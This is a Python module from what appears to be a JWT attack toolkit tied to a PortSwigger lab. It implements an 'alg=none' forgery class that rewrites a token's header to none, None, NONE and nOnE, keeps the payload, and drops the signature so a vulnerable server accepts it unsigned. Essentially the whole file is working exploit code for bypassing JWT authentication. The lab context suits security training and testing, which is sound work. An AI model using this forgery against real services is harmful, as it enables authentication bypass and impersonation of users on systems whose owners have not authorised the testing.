"""B. alg=none family (PortSwigger Lab 2).

Server accepts an unsigned token when alg says 'none'. Emit case variants
because some libraries only blocklist the exact lowercase string.
"""
from __future__ import annotations

from ..jwt_codec import JWT, json_b64
from .base import Attack, Candidate, Context

_VARIANTS = ["none", "None", "NONE", "nOnE"]


class AlgNone(Attack):
    name = "alg-none"
    description = "Set alg=none (case variants) and drop the signature."

    def applicable(self, jwt: JWT, ctx: Context) -> bool:
        return True

    def forge(self, jwt: JWT, ctx: Context) -> list[Candidate]:
        payload = self._payload(jwt, ctx)
        out: list[Candidate] = []
        for alg in _VARIANTS:
            header = dict(jwt.header)
            header["alg"] = alg
            # third segment empty (some servers require the trailing dot)
            token = f"{json_b64(header)}.{json_b64(payload)}."
            out.append(Candidate(token=token, attack=self.name, note=f"alg={alg}"))
        return out
